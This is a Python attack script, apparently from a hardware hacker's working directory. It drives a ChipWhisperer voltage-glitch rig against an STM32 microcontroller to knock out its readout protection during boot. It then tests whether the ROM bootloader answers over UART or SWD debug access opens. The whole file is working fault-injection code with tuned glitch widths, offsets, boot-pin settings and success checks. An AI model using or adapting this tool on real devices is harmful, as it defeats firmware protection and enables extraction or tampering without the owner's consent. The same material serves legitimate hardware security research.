#!/usr/bin/env python
"""uart_oracle_downgrade.py - PROVE the glitch can achieve UART, not just SWD.

Downgrade glitch (feed CUT, Siglent VCAP@0.6V anchor, proven window). BOOT0 HIGH so the
glitched boot (at transient RDP1) enters the STM32 system ROM bootloader, whose UART ACKs
0x7F->0x79 at RDP1. Each shot probes BOTH oracles and logs which fired:
  - UART: FTDI sends one 0x7F (bootloader autobaud), reads for 0x79 (ACK) [0x1F = NACK].
  - SWD : swd_try + RDP==0xFF.

BOOT1 is now driven LOW via Pico GP13 (jumper removed 2026-11-30; pad 28 is GP13-only), so
BOOT0 high + BOOT1 LOW deterministically selects the ROM system bootloader (not SRAM boot).
This is the boot mode the old runs could not force; it is the whole point of this attempt.

Reads:
  UART ACK (0x79)  -> *** glitch -> UART PROVEN *** (bootloader alive at RDP1, no SWD needed).
     On ACK we also send Get (0x00,0xFF) to confirm a real bootloader and log its version +
     command list (whether Read Memory 0x11 is offered - note it still NACKs at RDP1).
  SWD lands, UART silent with BOOT1 explicitly LOW -> no longer a "dead BOOT1" guess: the ROM
     bootloader is not greeting under a landed downgrade -> investigate autobaud/timing/8E1,
     not the boot pins. NOT a glitch-landing problem.

Env: EXT_MIN/MAX (fpb defaults 19700/20500) REPEAT(11) MAXSHOTS(2000) UART_WAIT_MS(15)
Run: /home/tdaly/.cwvenv/bin/python uart_oracle_downgrade.py
"""
import os, time, chipwhisperer as cw
import fpb_jg_dump as J
NRST=J.NRST
MAXSHOTS=int(os.environ.get('MAXSHOTS','2000')); UWAIT=float(os.environ.get('UART_WAIT_MS','15'))/1000.

def main():
    J.feed(cut=True)                          # feed CUT -> VCAP drops -> clean POR for the downgrade
    J.boot0(high=True); J.boot1(high=False)   # BOOT0 high + BOOT1 LOW = ROM system bootloader at RDP1
    ser=J.ser_open(); ser.timeout=0.2         # FTDI 115200 8E1 (bootloader wants 8E1)
    scope=cw.scope(); scope.clock.clkgen_freq=100e6
    for _ in range(30):
        if scope.clock.adc_locked: break
        time.sleep(0.2)
    try: scope.clock.adc_src='clkgen_x1'; scope.clock.reset_adc(); time.sleep(0.3); scope.adc.timeout=0.5
    except Exception: pass
    scope.adc.samples=24400; scope.adc.offset=0; scope.adc.basic_mode='rising_edge'; scope.adc.decimate=10
    g=scope.glitch; g.clk_src='clkgen'; g.output='enable_only'; g.trigger_src='ext_single'
    g.width=40; g.offset=-45; g.repeat=J.REPEAT
    scope.io.glitch_lp=True; scope.io.glitch_hp=False
    scope.trigger.triggers='tio3'; scope.io.tio3='high_z'
    scope.io.tio1='high_z'; scope.io.tio2='high_z'; setattr(scope.io,NRST,'high_z')  # tio1 disconnected (BOOT0 is Pico GP12)
    scope.io.target_pwr=True; time.sleep(0.3)
    J.sig_anchor('vcap')

    exts=list(range(J.EXT_MIN,J.EXT_MAX+1)); ntrig=uart=swd=0
    print(f'[.] dual-oracle downgrade: window {J.EXT_MIN}-{J.EXT_MAX}, BOOT0 high, UART 0x7F->0x79 + SWD',flush=True)
    for shot in range(1,MAXSHOTS+1):
        ext=exts[(shot-1)%len(exts)]
        setattr(scope.io,NRST,'high_z'); scope.io.target_pwr=False; time.sleep(J.OFF_MS/1000.)
        J.sig_arm(); g.ext_offset=ext; scope.arm(); scope.io.target_pwr=True
        try:
            if not scope.capture(): ntrig+=1
        except Exception: pass
        # --- UART oracle FIRST (bootloader running the glitched boot) ---
        time.sleep(UWAIT)
        ack=b''
        try:
            ser.reset_input_buffer(); ser.write(b'\x7f'); ser.flush(); time.sleep(0.03); ack=ser.read(4)
        except Exception: pass
        got_uart = (0x79 in ack)
        if got_uart: uart+=1
        # --- SWD oracle ---
        got_swd=False
        if J.swd_try() is not None:
            try: got_swd = (J.rdp_of()==0xff)
            except Exception: got_swd=False
        if got_swd: swd+=1
        if got_uart:
            print(f'[***] UART ACK (0x79) shot#{shot} ext={ext}  ack={ack.hex()}  SWD={got_swd}  <-- GLITCH -> UART PROVEN',flush=True)
            # confirm a real bootloader: Get (0x00,0xFF) -> ACK, N, version, N cmd bytes, ACK
            try:
                ser.reset_input_buffer(); ser.write(b'\x00\xff'); ser.flush(); time.sleep(0.05)
                gr=ser.read(32)
                if gr[:1]==b'\x79' and len(gr)>=3:
                    n=gr[1]; ver=gr[2]; cmds=gr[3:3+n]
                    has_rm=0x11 in cmds
                    print(f'[***] Get OK: ver=0x{ver:02x}  cmds={cmds.hex()}  ReadMem(0x11)_offered={has_rm}',flush=True)
                else:
                    print(f'[*] Get reply unexpected: {gr.hex() or "--"} (0x79 ACK was real; bootloader may need re-ACK)',flush=True)
            except Exception as e:
                print(f'[*] Get probe errored: {type(e).__name__} (ACK stands)',flush=True)
            break
        if got_swd and shot%1==0:
            print(f'[+] SWD RDP1 shot#{shot} ext={ext} but UART silent (ack={ack.hex() or "--"})',flush=True)
        if shot%50==0:
            print(f'    ...{shot}  trig={ntrig}  uart_acks={uart}  swd_lands={swd}',flush=True)
    print(f'[=] done: trig={ntrig} uart_acks={uart} swd_lands={swd}',flush=True)
    if uart==0 and swd>0:
        print('[!] SWD lands but UART NEVER ACKs -- with BOOT1 driven LOW (GP13), boot mode is no longer '
              'the suspect. The downgrade lands but the ROM bootloader is not greeting: check FTDI 8E1 / '
              'autobaud (single 0x7F, >1ms after VDD-rise), UART_WAIT_MS, and the TX/RX tap. NOT a glitch-landing failure.',flush=True)
    elif uart==0 and swd==0:
        print('[!] Neither oracle fired -> downgrade did not land in this window. Widen EXT_MIN/MAX or re-locate.',flush=True)
    J.feed(cut=False); scope.io.target_pwr=False
    try: ser.close()
    except Exception: pass
    try: scope.dis()
    except Exception: pass

if __name__=='__main__':
    main()
